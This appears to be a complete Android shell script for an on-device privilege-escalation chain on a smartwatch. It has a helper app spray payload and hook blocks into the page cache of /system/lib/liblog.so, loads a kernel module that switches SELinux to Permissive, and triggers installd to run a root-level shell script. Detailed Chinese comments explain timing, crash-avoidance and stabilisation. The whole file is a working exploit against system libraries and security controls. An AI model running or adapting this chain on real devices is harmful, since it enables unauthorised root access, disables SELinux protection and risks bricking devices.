#!/system/bin/sh
# _sumy_escalate.sh —— 载荷写入 + 中和 + 触发，全部在设备侧一个进程里完成。
#
# 【为什么必须是一个脚本】
# h1 是写进 /system/lib/liblog.so 页缓存里的钩子块。它一旦落地，任何映射 liblog 的进程
# 只要打一条日志就会跳进 payload；此时 uid0 通道若还没建立，init 一踩空就是
#   Fatal signal 6 (SIGABRT) in init → 内核 panic → 重启（用户反馈的「无限重启」）
# App 侧每条命令都要经 TCP/.dfr 中转一次（实测单程 300~800ms），而 DF app 喷完
# 17~36 个块只要 0.3~0.5 秒，先杀再让 App 发触发必然制造这个致命时间差。
# 脚本内部用 0.02s 粒度盯完成信号，喷完立刻中和，同一个进程紧接着触发。
export PATH=/system/bin
TMP=/data/local/tmp
L=$TMP/_zy_writes.txt
LOG=/sdcard/Android/data/com.furruka.ghost/files/t056.log
LOGDIR=/sdcard/Android/data/com.furruka.ghost/files
DF=com.furruka.ghost
BLK=$TMP/_zy_blk
RC=$TMP/_sumy_esc.rc
P27HEX=63616c2f746d702f722e73680000ffff
HOOKHEX=05f04ebb06f0c2ed0446686826680428
ts() { cut -d' ' -f1 /proc/uptime; }
say() { echo "SUM $*"; }
# 探测某个偏移上是否已经是我们要写的块（读页缓存，不触发执行）
probe() {
  cur=`dd if=/system/lib/liblog.so bs=1 skip=$1 count=16 2>/dev/null | od -An -tx1 | tr -d ' \n'`
  [ "$cur" = "$2" ]
}

# ---- 前置校验：任何一项不满足就直接退出，绝不在半成品状态下喷写 ----
say "begin up=$(ts)"
[ -s $TMP/r.sh ] || { say "FAIL r.sh missing"; exit 11; }
RSZ=`wc -c < $TMP/r.sh`
[ "$RSZ" -gt 1500 ] || { say "FAIL r.sh size=$RSZ (被脏重启清零)"; exit 12; }
NB=`ls $BLK 2>/dev/null | wc -l`
[ "$NB" -ge 36 ] || { say "FAIL blocks n=$NB"; exit 13; }
BSZ=`cat $BLK/h1 $BLK/h3 $BLK/s00 2>/dev/null | wc -c`
[ "$BSZ" = "48" ] || { say "FAIL blocks zeroed bsz=$BSZ"; exit 14; }
IDX=`od -An -tx1 $TMP/_chunk_idx 2>/dev/null | tr -d ' \n'`
[ "$IDX" = "50000000" ] || { say "FAIL chunk_idx=$IDX"; exit 15; }
[ "`wc -c < $TMP/m.img`" = "16777216" ] || { say "FAIL m.img"; exit 16; }
# payload 读的是 /data/media/0/m.img（= /sdcard/m.img），必须和内置镜像一致。
# 但这里只能尽力而为：CVE 注入出来的 uid2000 shell 没有 sdcard 组，
# md5sum / cp 到 /sdcard 往往直接失败。镜像通常已由 App 侧（有存储权限时）或
# 上一次成功提权放好；这一项失败不能中断整条链，否则明明能提权也被挡住。
IMS=`md5sum /sdcard/m.img 2>/dev/null | cut -d' ' -f1`
if [ "$IMS" != "3e1febb1d15192d7a9c0a08780d94371" ]; then
  cp -f $TMP/m.img /sdcard/m.img 2>/dev/null
  sync
  IMS=`md5sum /sdcard/m.img 2>/dev/null | cut -d' ' -f1`
  if [ "$IMS" = "3e1febb1d15192d7a9c0a08780d94371" ]; then
    say "ok sdcard m.img fixed"
  else
    say "warn sdcard m.img=$IMS (shell 改不动，沿用现有镜像)"
  fi
fi
chmod 777 $TMP $BLK 2>/dev/null
chmod 777 $BLK/* 2>/dev/null
# 完成信号有两种，谁的权限够就用谁：
#   log   —— DF app 自己写 t056.log 的 t292 done=1（adb shell 能读，最快）
#   probe —— 直接读 /system/lib/liblog.so 的最后一块，看它有没有落进页缓存
#            （CVE 注入的 uid2000 shell 没有 sdcard 组，读不到 DF app 的日志，只能走这条）
if [ -d $LOGDIR ] && [ -r $LOGDIR ]; then DETECT=log; else DETECT=probe; fi
say "prereq ok rsz=$RSZ blocks=$NB detect=$DETECT"

gen1() {
  echo "0x9600 /system/lib/liblog.so h3" > $L.tmp
  i=0; while [ $i -le 5 ]; do printf '0x%x /system/lib/liblog.so s%02d\n' $((0x97fc + i*16)) $i >> $L.tmp; i=$((i+1)); done
  k=0; while [ $k -le 17 ]; do printf '0x%x /system/lib/liblog.so p%02d\n' $((0x9604 + k*16)) $k >> $L.tmp; k=$((k+1)); done
  chmod 666 $L.tmp 2>/dev/null
  mv -f $L.tmp $L; chmod 666 $L
}
gen2() {
  i=0; while [ $i -le 5 ]; do printf '0x%x /system/lib/liblog.so s%02d\n' $((0x97fc + i*16)) $i > $L.tmp; i=$((i+1)); done
  k=18; while [ $k -le 27 ]; do printf '0x%x /system/lib/liblog.so p%02d\n' $((0x9604 + k*16)) $k >> $L.tmp; k=$((k+1)); done
  echo "0x3f64 /system/lib/liblog.so h1" >> $L.tmp
  chmod 666 $L.tmp 2>/dev/null
  mv -f $L.tmp $L; chmod 666 $L
}
# spray：拉起 DF app 把清单里的块喷进 liblog.so 页缓存，喷完立刻返回
#   $1 = 用来判定「这一遍喷完了」的偏移（gen1 用 p17 0x9714，gen2 用 p27 0x97b4）
#   $2 = 该偏移上应有的 32 位 hex
spray_once() {
  rm -f $LOG; sync
  dd if=/dev/zero of=$TMP/_ts_pid bs=1 count=4 2>/dev/null
  chmod 666 $TMP/_ts_pid
  rm -f $TMP/_t271_nop2
  # 上一次提权成功后 r.sh 会 pm disable-user 禁用 DF app 防止重喷；
  # 这次要重新喷写必须先解禁，否则 am start 拉不起来。
  pm enable $DF >/dev/null 2>&1
  am force-stop $DF; sleep 0.2
  # NEXT 必须保持前台：用 DF 导出 P1Receiver 后台 bind P2Service，绝不拉起 Activity。
  am broadcast -a com.ghost.P1 -n $DF/com.ghost.exploit.P1Receiver -f 0x00000020 >/dev/null 2>&1
  n=0; hit=0
  while [ $n -lt 700 ]; do
    if [ "$DETECT" = "log" ]; then
      if [ -f $LOG ] && grep -q 't292 done=1' $LOG 2>/dev/null; then hit=1; break; fi
    else
      probe $1 $2 && { hit=1; break; }
    fi
    n=$((n+1)); sleep 0.02
  done
  echo $hit
}
# DF app 的私有目录（j292.bin、_t084_p1_ext.bin 等）被强杀后可能损坏，
# 之后再启动只写 t083ci 而不喷块（真机实测：hit=0 之后紧接着喷 h1 必崩）。
# 清一次它的数据让它从 APK 重新解包，再试一遍。
spray() {
  H=`spray_once $1 $2`
  if [ "$H" != "1" ]; then
    say "retry spray (pm clear DF app)" >&2
    am force-stop $DF; pm clear $DF >/dev/null 2>&1; sync; sleep 0.8
    H=`spray_once $1 $2`
  fi
  echo $H
}
# 中和：先清空清单再杀，防止 P2Service 被系统复活后重读同一份清单继续喷写。
# 实测 DF app 写完不会自己退出，会无限重复 t065 blk0 —— 那才是打崩 init 的直接原因。
neutral() {
  : > $L
  am force-stop $DF; : > $L; sleep 0.15; am force-stop $DF
  sync
}

# 通道已经活着就直接复用，绝不再喷一遍载荷
# （h1 已在 liblog.so 页缓存里，再喷一遍等于把钩子重打一次，实测最容易失控）
if [ -f $TMP/.dfr/ready ] && grep -q 'uid=0' $TMP/.dfr/ready 2>/dev/null; then
  rm -f $TMP/.dfr/out
  echo "echo LIVE_REUSE" > $TMP/.dfr/cmd 2>/dev/null
  k=0; live=0
  while [ $k -lt 16 ]; do
    grep -q LIVE_REUSE $TMP/.dfr/out 2>/dev/null && { live=1; break; }
    k=$((k+1)); sleep 0.25
  done
  if [ "$live" = "1" ]; then
    say "reuse live channel pid=`sed -n 's/^pid=//p' $TMP/.dfr/ready`"
    say "end ready=YES enf=`getenforce` up=$(ts)"
    echo ok > $RC; sync; exit 0
  fi
  say "stale .dfr (r.sh 已死)，检查钩子残留"
fi

# ★ 关键护栏：h1 钩子块还在 liblog.so 页缓存里、而 uid0 通道已经没了，这种状态绝不能重喷。
# 钩子一旦落地，任何映射 liblog 的进程只要打一条日志就跳进 payload；此时 r.sh 若已不在，
# init 踩空就是 Fatal signal 6/11 → 内核 panic → 重启。真机反复踩过这条：
# 「上次提权成功后通道随进程消失，用户再点一次提权 → 立刻重启」。
# 正确做法是让用户重启手表（页缓存清空）再提权，而不是硬着头皮再写一遍。
if probe 0x3f64 $HOOKHEX; then
  say "FAIL hook still resident (h1 仍在 liblog 页缓存，重喷必然打崩 init)"
  echo no > $RC; sync; exit 31
fi

rm -rf $TMP/.dfr
: > $L
sync

gen1; A=`spray 0x9714 694600220b2700df012700df10bc04a3`; neutral; say "stage1 hit=$A up=$(ts)"
# 第一段没进去就绝不进第二段：第二段含 h1 钩子块，一旦落地而 uid0 通道没建立，
# init 一打日志就踩空 → SIGABRT → 内核 panic（这就是「无限重启」的成因），必须中止。
if [ "$A" != "1" ]; then
  say "FAIL stage1 no-hit (DF app 喷写失效，已中止；未写 h1，不会重启)"
  echo no > $RC; sync; exit 21
fi
gen2; B=`spray 0x97b4 $P27HEX`; neutral; say "stage2 hit=$B up=$(ts)"

# ---- 触发（顺序不能反，预算要收成最小集）----
# (a) WifiHAL 路径负责 finit_module 加载 dfk.ko → Permissive：
#     sm idle-maint 让 vold 绑 loop、init 挂 m.img 到 /vendor/lib/mediacas（提供 /k），
#     setprop debug.z* + svc wifi 让 WifiHAL openat("/vendor/lib/mediacas/k")+finit_module。
# (b) installd 路径负责 clone+execve r.sh 拉 uid0：cmd package compile。
#     Enforcing 下 installd execve shell_data_file(r.sh) 被 SELinux 拒，所以必须先 (a) 拿
#     Permissive，再 (b) compile —— 顺序颠倒则 .dfr 永不出现（真机实测两次）。
# 触发额度有限，连发多次 compile/wifi 会让 init 命中坏 trampoline SIGABRT（实测 10:51:42），
# 因此每一步只发一次，出现有效 ready 立刻停手，绝不补发。
sm idle-maint run >/dev/null 2>&1; sleep 1
sm fstrim >/dev/null 2>&1; sleep 2
for k in 0 1 2 3 4 5 6 7 8 9 10 11 12 13 14 15 16 17 18 19 20; do setprop debug.z$k 1; done
sleep 1
svc wifi disable >/dev/null 2>&1; sleep 1
svc wifi enable >/dev/null 2>&1
# 等 Permissive 真正落地（模块加载异步）
k=0
while [ $k -lt 12 ]; do
  [ "`getenforce`" = "Permissive" ] && break
  k=$((k+1)); sleep 1
done
say "SELinux=`getenforce` module=`cat /proc/modules 2>/dev/null | grep -c dfselperm`"

ready_ok() {
  [ -f $TMP/.dfr/ready ] || return 1
  grep -q 'uid=0' $TMP/.dfr/ready 2>/dev/null || return 1
  grep -q 'pid=' $TMP/.dfr/ready 2>/dev/null || return 1
  return 0
}

# 先等 vold/init 那条触发路径把 r.sh 拉起来（实测通常 1~3 秒就有 ready）。
# 只有等不到才走 installd compile —— 因为 `cmd package compile com.android.settings`
# 会拉起 dex2oat，在 860MB 的手表上直接把内核压进 OOM deadlock（实测 ~20 秒后 panic）。
say "→ 等待 vold/init 拉起 r.sh（最多 30s）"
j=0
while [ $j -lt 60 ]; do ready_ok && break; j=$((j+1)); sleep 0.5; done
if ready_ok; then
  say "READY@trigger j=$j（跳过 compile，避免 OOM）"
fi
# 兜底：改用 241KB 的 com.android.shell 做 verify，绝不再编译 com.android.settings
if ! ready_ok; then
  say "→ 兜底触发 installd（verify，com.android.shell）"
  cmd package compile -m verify -f com.android.shell > $TMP/_z2.txt 2>&1 &
  j=0
  while [ $j -lt 40 ]; do ready_ok && break; j=$((j+1)); sleep 0.5; done
  ready_ok && say "READY@verify j=$j"
fi
wait 2>/dev/null
R="NO"; [ -f $TMP/.dfr/ready ] && R="YES"
# ---- 在 shell 域彻底禁用 DF app，杜绝 P2Service 复活重喷写坏 hook ----
# r.sh 跑在 u:r:toolbox:s0 域，pm 需要 exec app_process32，toolbox 域读不了它，
# 所以 r.sh 里的 pm disable-user 静默失败：DF 保持 enabled=1，P2Service 复活
# 重喷 t065 blk0，把 h1 钩子 0x3f64 前 4 字节从 05f04ebb 写坏成 81b00546，
# init 踩坏 trampoline → Fatal signal 6 (SIGABRT)，约 35~90 秒后整机重启。
# 本脚本跑在 uid2000 shell 域，pm 可用；手动 pm clear + disable 后重启稳定
# （真机验证过）。pm clear 清掉 j292.bin 等残留载荷是关键，仅 disable 不够。
# 下次提权时 spray_once() 会先 pm enable 解禁，不影响重复提权。
if [ "$R" = "YES" ]; then
  am force-stop $DF >/dev/null 2>&1
  # 启动 sumyd：由 r.sh 以 uid0 执行，mlock 住 h1 钩子所在的 liblog 页缓存，
  # 防止 kswapd 回收/回写这些脏页导致后续崩溃（前人验证过的稳定化手段）。
  # 这里通过 .dfr 下发，不占用 App 侧的 relay。
  if [ -x $TMP/sumyd ]; then
    echo "chmod 755 $TMP/sumyd; setsid $TMP/sumyd </dev/null >/dev/null 2>&1 &" > $TMP/.dfr/cmd 2>/dev/null
    sleep 1
    : > $TMP/.dfr/cmd 2>/dev/null
    say "sumyd started"
  fi
  sync
  say "DF force-stopped"
fi
say "end ready=$R enf=`getenforce` up=$(ts)"
sync
if [ "$R" = "YES" ]; then echo "ok" > $RC; exit 0; else echo "no" > $RC; exit 20; fi
